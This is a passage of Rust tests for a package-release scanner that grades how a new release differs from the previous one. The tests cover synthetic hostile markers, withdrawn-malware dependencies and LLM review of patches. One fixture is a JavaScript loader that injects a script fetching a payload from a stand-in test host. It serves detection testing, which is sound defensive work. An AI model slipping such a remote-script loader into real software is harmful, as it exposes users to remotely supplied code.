    let launch = release("pkg-1.0.1", "const a = 'atomscan-drift-launch';\n");
    let hostile = release("pkg-1.0.2", "const a = 'atomscan-drift-hostile';\n");
    let compare = |old: &str, new: &str, extra: &[&str], code: i32| {
        let args = [&["--local", "-f", "json", "drift", old, new], extra].concat();
        let output = f.run(&mut f.command(&args), code, Duration::from_secs(60));
        serde_json::from_slice::<serde_json::Value>(&output.stdout).unwrap()
    };

    let quiet = compare(&plain, &plain, &[], 0);
    assert_eq!(quiet["verdict"], "benign");
    assert_eq!(quiet["findings"], serde_json::json!([]));

    // One suspicious finding is told, and is too little to convict.
    let gained = compare(&plain, &launch, &[], 0);
    assert_eq!(gained["verdict"], "benign");
    assert!(gained["changes_grade"].is_object(), "{gained}");
    assert_eq!(gained["release"]["unit"], "patch");
    let first = &gained["findings"][0];
    assert_eq!(first["id"], "objectives/test::drift-fixture-gains-launch");
    assert_eq!(
        (&first["path"], &first["about"]),
        (&"index.js".into(), &"change".into())
    );

    // One about the file and one about the change agree.
    let odd = release(
        "pkg-1.0.4",
        "const a = 'atomscan-drift-launch';\nconst b = 'atomscan-drift-odd';\n",
    );
    let seconded = compare(&plain, &odd, &[], 22);
    assert_eq!(seconded["verdict"], "suspicious");
    assert_eq!(seconded["changes_grade"], serde_json::Value::Null);

    let patch = f.root.path().join("release.diff");
    let added = compare(&plain, &hostile, &["--patch", patch.to_str().unwrap()], 23);
    assert_eq!(added["verdict"], "hostile");
    assert_eq!(
        fs::read_to_string(patch).unwrap(),
        "--- a/index.js\n+++ b/index.js\n@@ -1 +1 @@\n-const a = 'one';\n+const a = 'atomscan-drift-hostile';\n"
    );

    let output = f.run(
        &mut f.command(&["--local", "drift", &plain, &hostile]),
        23,
        Duration::from_secs(60),
    );
    let banner = String::from_utf8_lossy(&output.stderr);
    assert!(banner.contains("⚛️ Atomdrift Scan"));
    assert!(
        banner.contains(" rules") && !banner.contains(" hashes"),
        "{banner}"
    );
    let card = String::from_utf8(output.stdout).unwrap();
    for expected in [
        "◆  pkg-1.0.0 → pkg-1.0.2  patch",
        "Hostile · Synthetic hostile marker",
        "1.0.0 was benign",
        "Every + line below is absent from 1.0.0",
        "Behavior changed, by risk weight",
        "1 new behavior",
        "◆ Synthetic hostile marker\n       index.js:1  + const a = 'atomscan-drift-hostile';  was 'one'",
        "index.js  edited   +1 −1 lines",
    ] {
        assert!(card.contains(expected), "missing {expected:?} in {card}");
    }

    for noise in [
        "const a = 'one';",
        "Behavior groups",
        "Scanned alone",
        "Trait change",
        "Metric change",
        "Symbol change",
    ] {
        assert!(!card.contains(noise), "unexpected {noise:?} in {card}");
    }

    // Hostile on both sides is an exit status of its own, whatever else the
    // file changed, and only where a scan of the release says hostile too.
    // Dropping it is a clean change.
    let edited = release(
        "pkg-1.0.3",
        "const b = 1;\nconst a = 'atomscan-drift-hostile';\n",
    );
    let kept = compare(&hostile, &edited, &[], 13);
    assert_eq!(
        (&kept["verdict"], &kept["existing_verdict"]),
        (&"benign".into(), &"hostile".into())
    );
    assert_eq!(
        kept["existing"][0]["id"],
        "objectives/test::drift-fixture-hostile"
    );
    assert_eq!(kept["existing"][0]["path"], "index.js");
    f.run(
        &mut f.command(&["--local", "path", &edited]),
        1,
        Duration::from_secs(60),
    );
    compare(&hostile, &plain, &[], 0);

    // The testing flags take the rules' word away: from what was added, from
    // what both sides have, and from the grades of either side.
    for (flag, said, crits) in [
        ("--test-trait-downgrades", "downgraded", vec!["notable"]),
        ("--test-trait-drops", "dropped", vec![]),
    ] {
        let added = compare(&plain, &hostile, &[flag], 0);
        assert_eq!(added["traits"], said);
        assert_eq!(added["new_grade"]["verdict"], "benign", "{added}");
        let told = added["findings"].as_array().unwrap();
        let told: Vec<_> = told.iter().map(|f| f["crit"].as_str().unwrap()).collect();
        assert_eq!(told, crits, "{added}");
        // The notable go with the rest: "Backdoored release" can be one.
        let launch = compare(&plain, &launch, &[flag], 0);
        assert_eq!(
            launch["findings"].as_array().unwrap().is_empty(),
            said == "dropped"
        );
        let kept = compare(&hostile, &edited, &[flag], 0);
        assert_eq!(kept["existing"], serde_json::json!([]));
    }
    assert_eq!(kept.get("traits"), None, "only a test says so");
    f.run(
        &mut f.command(&[
            "drift",
            &plain,
            &hostile,
            "--test-trait-drops",
            "--test-trait-downgrades",
        ]),
        64,
        Duration::from_secs(60),
    );
    // No failure exits as a finding would.
    for (args, code) in [
        (&["drift", &plain, "no-such-file.js"][..], 66),
        (&["drift", &plain], 64),
        (&["-f", "tiny", "drift", &plain, &hostile], 64),
        (&["--offline", "drift", &plain, "npm/left-pad@1.3.0"], 69),
        (&["--drift", "path", "no-such-file.js"], 66),
        (&["--drift=sometimes", "path", &plain], 64),
        (&["--drift", "purl", "not-a-purl"], 64),
    ] {
        f.run(&mut f.command(args), code, Duration::from_secs(60));
    }
}

/// `drift` and a scan under `--drift` answer the same question about the same
/// release, so they exit alike. A plain scan keeps its own statuses.
#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn a_scan_under_drift_exits_as_drift_does() {
    use fletch::fetch::{BlobCache, Fixtures, fetch_ref, previous_version};
    use fletch::{RefKind, RefLocator, Reference};

    let f = Fixture::new();
    let rule_dir = f.traits.join("objectives/test");
    fs::create_dir_all(&rule_dir).unwrap();
    fs::write(
        rule_dir.join("standing-fixture.yaml"),
        r"
defaults: {platforms: [unix, windows], for: [javascript]}
traits:
  - id: standing-fixture-hostile
    desc: Synthetic hostile marker
    crit: hostile
    conf: 1.0
    if: {type: string_literal, exact: atomscan-standing-hostile}
",
    )
    .unwrap();
    let hostile = "const a = 'atomscan-standing-hostile';\n";
    let releases = [
        ("1.0.0", "const a = 1;\n".to_owned()),
        ("1.1.0", hostile.to_owned()),
        ("1.2.0", format!("const b = 2;\n{hostile}")),
        ("1.3.0", "const b = 3;\n".to_owned()),
    ];
    let mut net = Fixtures::default()
        .with(
            "https://registry.npmjs.org/standing",
            br#"{"name":"standing","versions":{"1.0.0":{},"1.1.0":{},"1.2.0":{},"1.3.0":{}}}"#,
        )
        .with(
            "https://api.npmjs.org/downloads/point/last-month/standing",
            br#"{"downloads":1}"#,
        );
    for (version, code) in &releases {
        let mut tar = tar::Builder::new(Vec::new());
        let manifest = format!(r#"{{"name":"standing","version":"{version}"}}"#);
        for (name, body) in [
            ("package/package.json", manifest.as_str()),
            ("package/index.js", code),
        ] {
            let mut header = tar::Header::new_gnu();
            header.set_size(body.len() as u64);
            header.set_mode(0o644);
            tar.append_data(&mut header, name, body.as_bytes()).unwrap();
        }
        net = net.with(
            &format!("https://registry.npmjs.org/standing/-/standing-{version}.tgz"),
            &tar.into_inner().unwrap(),
        );
    }
    let cache_root = f.root.path().join(if cfg!(target_os = "macos") {
        "Library/Caches"
    } else {
        "cache"
    });
    let cache = BlobCache::with_dir(cache_root.join("fletch/refs"));
    assert_eq!(
        previous_version("pkg:npm/standing@1.1.0", &net, &cache),
        Ok(Some("pkg:npm/standing@1.0.0".into()))
    );
    for (version, _) in &releases {
        let locator = RefLocator::Purl(format!("pkg:npm/standing@{version}"));
        let (record, _) = fletch::registry::lookup_recorded(&locator, &net, &cache);
        assert!(record.is_ok(), "{version}: {record:?}");
        let reference = Reference::new(locator, RefKind::Dependency, "cli", "");
        assert!(fetch_ref(&reference, &net, &cache).content_sha256.is_some());
    }
    let run = |args: &[&str], version: &str, code: i32| {
        let package = format!("npm/standing@{version}");
        let mut cmd = f.command(&[&["--local", "-f", "json"], args, &[&package]].concat());
        for key in ["HTTPS_PROXY", "HTTP_PROXY", "ALL_PROXY", "https_proxy"] {
            cmd.env(key, "http://127.0.0.1:1");
        }
        cmd.env_remove("NO_PROXY").env_remove("no_proxy");
        f.run(&mut cmd, code, Duration::from_secs(60))
    };

    for (version, plain, compared) in [("1.1.0", 1, 23), ("1.2.0", 1, 13), ("1.3.0", 0, 0)] {
        run(&["purl"], version, plain);
        run(&["drift"], version, compared);
        run(&["--drift=slow", "purl"], version, compared);
    }
    let kept = run(&["--drift=slow", "purl"], "1.2.0", 13);
    let kept: serde_json::Value = serde_json::from_slice(&kept.stdout).unwrap();
    assert_eq!(kept["drift"]["verdict"], "benign", "{kept}");
    assert_eq!(kept["drift"]["existing_verdict"], "hostile", "{kept}");

    // With no earlier release `drift` has nothing to do. A scan still has its
    // own verdict to give, and says that nothing was compared.
    run(&["drift"], "1.0.0", 66);
    let first = run(&["--drift=slow", "purl"], "1.0.0", 0);
    assert!(String::from_utf8_lossy(&first.stderr).contains("no earlier release"));
}

/// What the newer side refers to and the older one does not is fetched and
/// scanned, and a hostile one convicts a release that is clean itself. What
/// both refer to is not fetched again.
#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn drift_judges_what_the_newer_release_newly_refers_to() {
    use fletch::fetch::{BlobCache, Fixtures, Outcome, fetch_ref};
    use fletch::{RefKind, RefLocator, Reference};

    const PAYLOAD: &str = "https://assets.atomdrift-replay.test/assets/payload.js";
    let f = Fixture::new();
    let rule_dir = f.traits.join("objectives/test");
    fs::create_dir_all(&rule_dir).unwrap();
    fs::write(
        rule_dir.join("payload-fixture.yaml"),
        r"
defaults:
  platforms: [unix, windows]
  for: [javascript]
traits:
  - id: payload-fixture-hostile
    desc: Synthetic hostile marker
    crit: hostile
    conf: 1.0
    if: {type: string_literal, exact: atomscan-drift-payload}
",
    )
    .unwrap();
    let cache_root = f.root.path().join(if cfg!(target_os = "macos") {
        "Library/Caches"
    } else {
        "cache"
    });
    let cache = BlobCache::with_dir(cache_root.join("fletch/refs"));
    let net = Fixtures::default().with_headers(
        PAYLOAD,
        b"const fixture = 'atomscan-drift-payload';",
        &[("content-type", "application/javascript")],
    );
    let reference = Reference::new(
        RefLocator::Url(PAYLOAD.into()),
        RefKind::UrlFetch,
        "test",
        PAYLOAD,
    );
    assert_eq!(fetch_ref(&reference, &net, &cache).outcome, Outcome::Ok);

    let loader = format!(
        "function fixture(document) {{ const s = document.createElement('script'); \
         s.src = '{PAYLOAD}'; document.head.appendChild(s); }}\n"
    );
    let release = |name: &str, body: &str| {
        let dir = f.root.path().join(name);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("index.js"), body).unwrap();
        dir.to_str().unwrap().to_owned()
    };
    let plain = release("pkg-1.0.0", "const a = 'one';\n");
    let loads = release("pkg-1.0.1", &loader);
    let still_loads = release("pkg-1.0.2", &format!("const a = 'two';\n{loader}"));
    let compare = |old: &str, new: &str, extra: &[&str], code: i32| {
        let args = [&["--local", "-f", "json", "drift", old, new], extra].concat();
        let mut cmd = f.command(&args);
        for key in ["HTTPS_PROXY", "HTTP_PROXY", "ALL_PROXY", "https_proxy"] {
            cmd.env(key, "http://127.0.0.1:1");
        }
        cmd.env_remove("NO_PROXY").env_remove("no_proxy");
        let output = f.run(&mut cmd, code, Duration::from_secs(60));
        serde_json::from_slice::<serde_json::Value>(&output.stdout).unwrap()
    };

    let added = compare(&plain, &loads, &[], 23);
    assert_eq!(added["verdict"], "hostile");
    assert_eq!(added["references"], 1);
    let first = &added["findings"][0];
    assert_eq!(
        (&first["id"], &first["about"], &first["path"]),
        (&PAYLOAD.into(), &"reference".into(), &"index.js".into())
    );

    let kept = compare(&loads, &still_loads, &[], 0);
    assert_eq!(kept["references"], 0);
    let unfollowed = compare(&plain, &loads, &["--follow=none"], 0);
    assert_eq!(unfollowed["references"], 0);
}

/// npm replaces malware it takes down with a placeholder. A package that asks
/// for what was there before is hostile to a scan, and a release that starts to
/// ask for it is hostile to `drift`. Asking for the placeholder itself, or for
/// an ordinary package that has one among its releases, is neither.
#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn a_dependency_on_withdrawn_malware_is_hostile_to_scan_and_drift() {
    use fletch::fetch::{BlobCache, Fixtures, fetch_ref};
    use fletch::{RefKind, RefLocator, Reference};

    let f = Fixture::new();
    // The id is the shipped rule's, which the verdict knows by name.
    let rule_dir = f
        .traits
        .join("objectives/supply-chain/security-hold/dependency");
    fs::create_dir_all(&rule_dir).unwrap();
    fs::write(
        rule_dir.join("traits.yaml"),
        r"
defaults:
  platforms: [unix, windows]
  for: [package.json]
traits:
  - id: depends-on-withdrawn-malware
    desc: Synthetic withdrawn dependency
    crit: hostile
    conf: 0.97
    if: {type: metrics, field: references.withdrawn_release_count, min: 1}
",
    )
    .unwrap();
    let held = |name: &str| {
        format!(
            r#"{{"name":"{name}","description":"security holding package",
                "dist-tags":{{"latest":"0.0.1-security"}},
                "time":{{"0.0.1-security":"2018-11-29T16:56:02.951Z"}},
                "versions":{{"0.0.1-security":{{"description":"security holding package"}}}}}}"#
        )
    };
    let live = r#"{"name":"drift-live","description":"Runtime library",
        "dist-tags":{"latest":"2.8.1"},
        "time":{"0.0.1-security":"2016-01-01T00:00:00.000Z","2.8.1":"2016-10-31T00:00:00.000Z"},
        "versions":{"0.0.1-security":{},"2.8.1":{}}}"#;
    let net = Fixtures::default()
        .with(
            "https://registry.npmjs.org/drift-taken-down",
            held("drift-taken-down").as_bytes(),
        )
        .with(
            "https://registry.npmjs.org/drift-reserved",
            held("drift-reserved").as_bytes(),
        )
        .with("https://registry.npmjs.org/drift-live", live.as_bytes());
    let cache_root = f.root.path().join(if cfg!(target_os = "macos") {
        "Library/Caches"
    } else {
        "cache"
    });
    let cache = BlobCache::with_dir(cache_root.join("fletch/refs"));
    for purl in [
        "pkg:npm/drift-taken-down?version_requirement=%5E0.1.0",
        "pkg:npm/drift-reserved?version_requirement=%5E0.0.1-security",
        "pkg:npm/drift-live?version_requirement=%5E2.0.0",
    ] {
        let reference = Reference::new(
            RefLocator::Purl(purl.into()),
            RefKind::Dependency,
            "package.json",
            "dependencies",
        );
        // Only the registry's answers are wanted; there is no tarball to get.
        let _ = fetch_ref(&reference, &net, &cache);
    }

    let release = |dir: &str, version: &str, dependencies: &str| {
        let dir = f.root.path().join(dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("package.json"),
            format!(
                r#"{{"name":"fixture","version":"{version}","dependencies":{{{dependencies}}}}}"#
            ),
        )
        .unwrap();
        dir.to_str().unwrap().to_owned()
    };
    let plain = release("plain", "1.0.0", r#""drift-live":"^2.0.0""#);
    let stub = release(
        "stub",
        "1.0.1",
        r#""drift-live":"^2.0.0","drift-reserved":"0.0.1-security""#,
    );
    let victim = release(
        "victim",
        "1.0.1",
        r#""drift-live":"^2.0.0","drift-taken-down":"^0.1.0""#,
    );
    let still = release(
        "still",
        "1.0.2",
        r#""drift-taken-down":"^0.1.0","drift-live":"^2.0.0""#,
    );
    let run = |args: &[&str], code: i32| {
        let mut cmd = f.command(&[&["--local", "-f", "json"], args].concat());
        for key in ["HTTPS_PROXY", "HTTP_PROXY", "ALL_PROXY", "https_proxy"] {
            cmd.env(key, "http://127.0.0.1:1");
        }
        cmd.env_remove("NO_PROXY").env_remove("no_proxy");
        let output = f.run(&mut cmd, code, Duration::from_secs(60));
        String::from_utf8(output.stdout).unwrap()
    };

    // Padding the manifest does not hide it.
    let padded = release(
        "padded",
        "1.0.1",
        &format!(
            r#""drift-live":"^2.0.0","drift-taken-down":"^0.1.0"}},"description":"{}","x":{{"#,
            "word ".repeat(8 * 1024)
        ),
    );
    for bad in [&victim, &padded] {
        let told = run(&["path", bad], 1);
        assert!(told.contains("depends-on-withdrawn-malware"), "{told}");
    }
    for quiet in [&plain, &stub] {
        let told = run(&["path", quiet], 0);
        assert!(!told.contains("depends-on-withdrawn-malware"), "{told}");
    }
    // Nothing was asked, so nothing is known.
    run(&["--follow=none", "path", &victim], 0);

    let added: serde_json::Value =
        serde_json::from_str(&run(&["drift", &plain, &victim], 23)).unwrap();
    assert_eq!(added["verdict"], "hostile");
    let first = &added["findings"][0];
    assert_eq!(
        (&first["id"], &first["about"], &first["path"]),
        (
            &"objectives/supply-chain/security-hold/dependency::depends-on-withdrawn-malware"
                .into(),
            &"reference".into(),
            &"package.json".into()
        )
    );
    run(&["drift", &plain, &stub], 0);
    // The older release asked for it too, and dropping it is no offence.
    run(&["drift", &victim, &still], 0);
    run(&["drift", &victim, &plain], 0);
}

/// A package named alone is held against the release before it, which its
/// registry names, and a model reads the change beside the changelog. Its
/// alarm raises the verdict; its silence, or its absence, changes nothing.
fn write_serialization_rule(traits: &Path) {
    let rule_dir = traits.join("micro-behaviors/data/serialization/json");
    fs::create_dir_all(&rule_dir).unwrap();
    fs::write(
        rule_dir.join("serialization.yaml"),
        r"
defaults: {platforms: [unix, windows], for: [javascript]}
traits:
  - id: stringify
    desc: Serializes a JavaScript value as JSON
    crit: notable
    if: {type: symbol, kind: call, exact: JSON.stringify}
composite_rules:
  - id: adds-serialization
    desc: Adds JSON serialization to a release
    crit: notable
    all:
      - gained: micro-behaviors/data/serialization/json::stringify
",
    )
    .unwrap();
}

fn serve_json_http(mut handler: impl FnMut(&str, Vec<u8>) -> String + Send + 'static) -> String {
    use std::io::{BufRead as _, BufReader, Read as _};
    use std::net::TcpListener;

    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let mut stream = BufReader::new(stream.unwrap());
            let mut request_line = String::new();
            stream.read_line(&mut request_line).unwrap();
            let mut len = 0;
            loop {
                let mut header = String::new();
                stream.read_line(&mut header).unwrap();
                if header.trim().is_empty() {
                    break;
                }
                if let Some(size) = header.to_ascii_lowercase().strip_prefix("content-length:") {
                    len = size.trim().parse().unwrap();
                }
            }
            let mut body = vec![0; len];
            stream.read_exact(&mut body).unwrap();
            let reply = handler(&request_line, body);
            write!(
                stream.get_mut(),
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{reply}",
                reply.len()
            )
            .unwrap();
        }
    });
    url
}

#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn drift_finds_the_release_before_and_asks_the_llm_what_went_unsaid() {
    use fletch::fetch::{BlobCache, Fixtures, fetch_ref, previous_version};
    use fletch::{RefKind, RefLocator, Reference};

    let f = Fixture::new();
    // The new behavior is enough to ask, without raising the verdict.
    write_serialization_rule(&f.traits);
    let tarball = |changelog: &str, code: &str| {
        let mut tar = tar::Builder::new(Vec::new());
        for (name, body) in [
            ("package/package.json", r#"{"name":"drift-quiet"}"#),
            ("package/CHANGELOG.md", changelog),
            ("package/index.js", code),
        ] {
            let mut header = tar::Header::new_gnu();
            header.set_size(body.len() as u64);
            header.set_mode(0o644);
            tar.append_data(&mut header, name, body.as_bytes()).unwrap();
        }
        tar.into_inner().unwrap()
    };
    let url = |version: &str| {
        format!("https://registry.npmjs.org/drift-quiet/-/drift-quiet-{version}.tgz")
    };
    let net = Fixtures::default()
        .with(
            "https://registry.npmjs.org/drift-quiet",
            br#"{"name":"drift-quiet","versions":{"1.9.0":{},"1.10.0":{},"1.11.0-rc.1":{},"1.11.0":{}}}"#,
        )
        .with(&url("1.10.0"), &tarball("# 1.10.0\n", "const a = 1;\n"))
        .with(
            &url("1.11.0"),
            &tarball(
                "# 1.11.0\nFix a typo.\n# 1.10.0\n",
                "const a = 1;\nconst quiet = JSON.stringify({ value: 2 });\n",
            ),
        );
    let cache_root = f.root.path().join(if cfg!(target_os = "macos") {
        "Library/Caches"
    } else {
        "cache"
    });
    let cache = BlobCache::with_dir(cache_root.join("fletch/refs"));
    assert_eq!(
        previous_version("pkg:npm/drift-quiet@1.11.0", &net, &cache),
        Ok(Some("pkg:npm/drift-quiet@1.10.0".into()))
    );
    for version in ["1.10.0", "1.11.0"] {
        let reference = Reference::new(
            RefLocator::Purl(format!("pkg:npm/drift-quiet@{version}")),
            RefKind::Dependency,
            "cli",
            "",
        );
        let record = fetch_ref(&reference, &net, &cache);
        assert!(
            record.content_sha256.is_some(),
            "{version}: {:?}",
            record.outcome
        );
    }

    // An endpoint that gives every question the same `answer`.
    let serve = |answer: &'static str| {
        let (asked, questions) = std::sync::mpsc::channel::<String>();
        let url = serve_json_http(move |line, body| {
            if line.starts_with("GET") {
                serde_json::json!({"data": [{"id": "mock-70b"}]})
            } else {
                let _ = asked.send(String::from_utf8(body).unwrap());
                serde_json::json!({"choices": [{"message": {"content": answer}, "finish_reason": "stop"}]})
            }
            .to_string()
        });
        (format!("--llm={url}/v1"), questions)
    };
    let command = |args: &[&str]| {
        let mut cmd = f.command(args);
        for key in ["HTTPS_PROXY", "ALL_PROXY", "https_proxy"] {
            cmd.env(key, "http://127.0.0.1:1");
        }
        cmd.env("NO_PROXY", "127.0.0.1")
            .env("no_proxy", "127.0.0.1");
        cmd.env("SCAN_LLM_KEY", "test");
        cmd
    };
    let run = |extra: &[&str], target: &[&str], code: i32| -> serde_json::Value {
        let args = [&["--local", "-f", "json"], extra, &["drift"], target].concat();
        let output = f.run(&mut command(&args), code, Duration::from_secs(60));
        assert!(!String::from_utf8_lossy(&output.stderr).contains("Atomdrift Scan v"));
        serde_json::from_slice(&output.stdout).unwrap_or_default()
    };
    let package = "npm/drift-quiet@1.11.0";

    let alone = run(&[], &[package], 0);
    assert_eq!(
        alone["old"], "pkg:npm/drift-quiet@1.10.0",
        "not 1.9.0 or a prerelease"
    );
    assert_eq!(alone.get("llm"), None);
    assert!(alone["findings"].as_array().unwrap().iter().any(|row| {
        row["id"] == "micro-behaviors/data/serialization/json::adds-serialization"
            && row["crit"] == "notable"
    }));

    let (alarm, questions) = serve(
        r#"{"changes":[{"path":"index.js","description":"adds JSON serialization","grade":"hostile"}],"summary":"undocumented","grade":"hostile","silent_patch":true}"#,
    );
    let raised = run(&[&alarm], &[package], 22);
    assert_eq!(raised["verdict"], "suspicious");
    assert_eq!(raised["llm"]["opinion"]["grade"], "hostile");
    assert_eq!(raised["llm"]["opinion"]["changes"][0]["path"], "index.js");
    let question = questions.recv_timeout(Duration::from_secs(5)).unwrap();
    let (log, patch) = question.split_once("== PATCH EXCERPTS").unwrap();
    assert!(
        log.contains("Fix a typo.") && !patch.contains("Fix a typo."),
        "{question}"
    );
    assert!(
        patch.contains("+const quiet = JSON.stringify("),
        "{question}"
    );

    // The card shows the combined verdict and the model's own assessment.
    let mut cmd = command(&["--local", &alarm, "drift", package]);
    let card = String::from_utf8(f.run(&mut cmd, 22, Duration::from_secs(60)).stdout).unwrap();
    for expected in [
        "npm/drift-quiet  1.10.0 → 1.11.0  minor",
        "Suspicious · This release needs review",
        "LLM hostile · undocumented",
        "Possible undocumented security fix",
        "+ const quiet = JSON.stringify(",
    ] {
        assert!(card.contains(expected), "missing {expected:?} in {card}");
    }
    assert_eq!(questions.try_iter().count(), 1);

    // The same question can be read without anyone being asked it.
    let mut cmd = f.command(&["--local", "drift", package, "--test-prompt"]);
    let shown = f.run(&mut cmd, 0, Duration::from_secs(60));
    assert!(!String::from_utf8_lossy(&shown.stderr).contains("Atomdrift Scan v"));
    let shown = String::from_utf8(shown.stdout).unwrap();
    assert!(
        shown.starts_with("== SYSTEM ==\nReview the added code"),
        "{shown}"
    );
    assert!(shown.contains("+const quiet = JSON.stringify(") && shown.contains("Fix a typo."));
    assert!(questions.try_recv().is_err(), "nobody was asked");

    let (calm, _calm) = serve(r#"{"changes":[],"summary":"fine","grade":"benign"}"#);
    assert_eq!(
        run(&[&calm], &[package], 0)["llm"]["opinion"]["grade"],
        "benign"
    );
    let (lost, lost_questions) = serve("I cannot help with that.");
    assert!(run(&[&lost], &[package], 0)["llm"]["error"].is_string());
    assert_eq!(lost_questions.try_iter().count(), 2, "asked once more");

    let file = f.root.path().join("lone.js");
    fs::write(&file, "const a = 1;\n").unwrap();
    let edited = f.root.path().join("edited.js");
    fs::write(&edited, "const a = 2;\n").unwrap();
    let quiet = run(
        &[&alarm],
        &[file.to_str().unwrap(), edited.to_str().unwrap()],
        0,
    );
    assert_eq!(quiet.get("llm"), None);
    let mut cmd = command(&[
        "--local",
        &alarm,
        "drift",
        file.to_str().unwrap(),
        edited.to_str().unwrap(),
    ]);
    let card = String::from_utf8(f.run(&mut cmd, 0, Duration::from_secs(60)).stdout).unwrap();
    assert!(card.contains("LLM · Skipped. No qualifying behavior changes."));
    assert!(questions.try_recv().is_err(), "no behavior was gained");

    // Nothing says what came before a file, or before the first release.
    run(&[], &[file.to_str().unwrap()], 64);
    run(&[], &["npm/drift-quiet@1.9.0"], 66);
}

#[test]
fn drift_upload_renews_both_artifacts_and_only_the_newer_drift() {
    use serde_json::{Value, json};
    use sha2::{Digest as _, Sha256};

    let f = Fixture::new();
    write_serialization_rule(&f.traits);
    let gate = f
        .traits
        .join("micro-behaviors/communications/http/cookie-store");
    fs::create_dir_all(&gate).unwrap();
    fs::write(
        gate.join("gate.yaml"),
        r"
defaults: {platforms: [unix, windows], for: [javascript]}
traits:
  - id: document-cookie-split-iterate
    desc: Synthetic standalone review marker
    crit: notable
    if: {type: string_literal, exact: review-fixture}
",
    )
    .unwrap();
    let before_dir = f.root.path().join("before");
    let after_dir = f.root.path().join("after");
    let earlier = b"const marker = 'review-fixture';\nconst greeting = { text: 'hello' };\n";
    let newer =
        b"const marker = 'review-fixture';\nconst greeting = JSON.stringify({ text: 'hello' });\n";
    for (dir, code) in [
        (&before_dir, earlier.as_slice()),
        (&after_dir, newer.as_slice()),
    ] {
        fs::create_dir_all(dir).unwrap();
        fs::write(dir.join("greeting.js"), code).unwrap();
        fs::write(dir.join("unchanged.js"), "const label = 'example';\n").unwrap();
    }
    let digest = |bytes: &[u8]| -> String {
        Sha256::digest(bytes)
            .iter()
            .map(|byte| format!("{byte:02x}"))
            .collect()
    };
    let older_digest = digest(earlier);
    let newer_digest = digest(newer);

    let (observed, requests) = std::sync::mpsc::channel();
    let url = serve_json_http(move |first, body| {
        let route = first.split_whitespace().nth(1).unwrap();
        let response = match route {
            "/_/replica" => json!({"replica": false}),
            "/v1/intake/held" => json!({"known": []}),
            "/v1/intake/upload" | "/v1/work/result" => json!({}),
            "/v1/chat/completions" => {
                let answer = if String::from_utf8_lossy(&body).contains("== PATCH EXCERPTS") {
                    r#"{"changes":[],"summary":"Routine serialization change","grade":"benign"}"#
                } else {
                    r#"{"grade":"hostile","reason":"Synthetic standalone review"}"#
                };
                json!({"choices": [{"message": {"content": answer}, "finish_reason": "stop"}]})
            }
            other => panic!("unexpected route {other}"),
        }
        .to_string();
        observed.send((route.to_owned(), body)).unwrap();
        response
    });

    // Exercise the legacy environment alias for a single file and the current
    // variable for a directory release containing a changed and unchanged file.
    for (variable, old, new, diff_questions) in [
        (
            "SCAN_UPLOAD",
            before_dir.join("greeting.js"),
            after_dir.join("greeting.js"),
            1,
        ),
        ("SCAN_HOPPER", before_dir.clone(), after_dir.clone(), 2),
    ] {
        let llm = format!("--llm={url}/v1");
        let mut cmd = f.command(&[
            "drift",
            "--local",
            "--follow=none",
            "--format=json",
            &llm,
            "--llm-model=fixture",
            old.to_str().unwrap(),
            new.to_str().unwrap(),
        ]);
        cmd.env(variable, &url).env("SCAN_LLM_KEY", "test");
        cmd.env("NO_PROXY", "127.0.0.1")
            .env("no_proxy", "127.0.0.1");
        let output = f.run(&mut cmd, 0, Duration::from_secs(60));
        let report: Value = serde_json::from_slice(&output.stdout).unwrap();
        assert_eq!(report["llm"]["opinion"]["grade"], "benign");
        assert_eq!(report["verdict"], "benign");
        let received: Vec<_> = requests.try_iter().collect();
        let questions = received
            .iter()
            .filter(|(route, _)| route == "/v1/chat/completions");
        assert_eq!(
            questions
                .clone()
                .filter(|(_, body)| String::from_utf8_lossy(body).contains("== PATCH EXCERPTS"))
                .count(),
            diff_questions
        );
        if variable == "SCAN_UPLOAD" {
            assert_eq!(questions.count(), diff_questions + 2);
        }
        let intake: Vec<_> = received
            .iter()
            .filter(|(route, _)| route == "/v1/intake/upload")
            .collect();
        assert_eq!(intake.len(), 2);
        for digest in [&older_digest, &newer_digest] {
            assert!(
                intake
                    .iter()
                    .any(|(_, body)| String::from_utf8_lossy(body).contains(digest))
            );
        }
        let results: Vec<Value> = received
            .into_iter()
            .filter(|(route, _)| route == "/v1/work/result")
            .map(|(_, body)| {
                let body = if body.starts_with(&[0x28, 0xb5, 0x2f, 0xfd]) {
                    zstd::decode_all(body.as_slice()).unwrap()
                } else {
                    body
                };
                serde_json::from_slice(body.split(|&byte| byte == b'\n').nth(1).unwrap()).unwrap()
            })
            .collect();
        assert_eq!(results.len(), 2);
        let baseline = results
            .iter()
            .find(|r| r["sha256"] == older_digest)
            .unwrap();
        assert!(baseline["verdict"].is_object());
        assert_eq!(baseline["llm"]["class"], "hostile");
        assert!(baseline.get("drift_traits").is_none());
        assert!(baseline.get("drift_heuristic").is_none());
        assert!(baseline.get("drift_llm").is_none());
        assert!(baseline.get("drift_ml").is_none());
        let updated = results
            .iter()
            .find(|r| r["sha256"] == newer_digest)
            .unwrap();
        assert_eq!(updated["llm"]["class"], "hostile");
        assert_eq!(updated["drift_heuristic"]["base"], older_digest);
        assert_eq!(updated["drift_traits"]["base"], older_digest);
        assert_eq!(
            updated["drift_traits"]["patch"],
            updated["drift_heuristic"]["patch"]
        );
        assert_eq!(updated["drift_llm"]["base"], older_digest);
        assert_eq!(updated["drift_llm"]["class"], "benign");
        assert!(updated["drift_llm"].get("grade").is_none());
        assert_eq!(
            updated["drift_llm"]["patch"],
            updated["drift_heuristic"]["patch"]
        );
        assert_eq!(updated["drift_ml"]["base"], older_digest);
        assert_eq!(
            updated["drift_ml"]["patch"],
            updated["drift_heuristic"]["patch"]
        );
        assert_eq!(updated["drift_ml"]["class"], updated["ml"]["class"]);
        assert_eq!(updated["drift_ml"]["prob"], updated["ml"]["prob"]);
    }

    // Test prompts must work even when an uploader is configured in the shell.
    let mut cmd = f.command(&[
        "drift",
        "--test-prompt",
        before_dir.to_str().unwrap(),
        after_dir.to_str().unwrap(),
    ]);
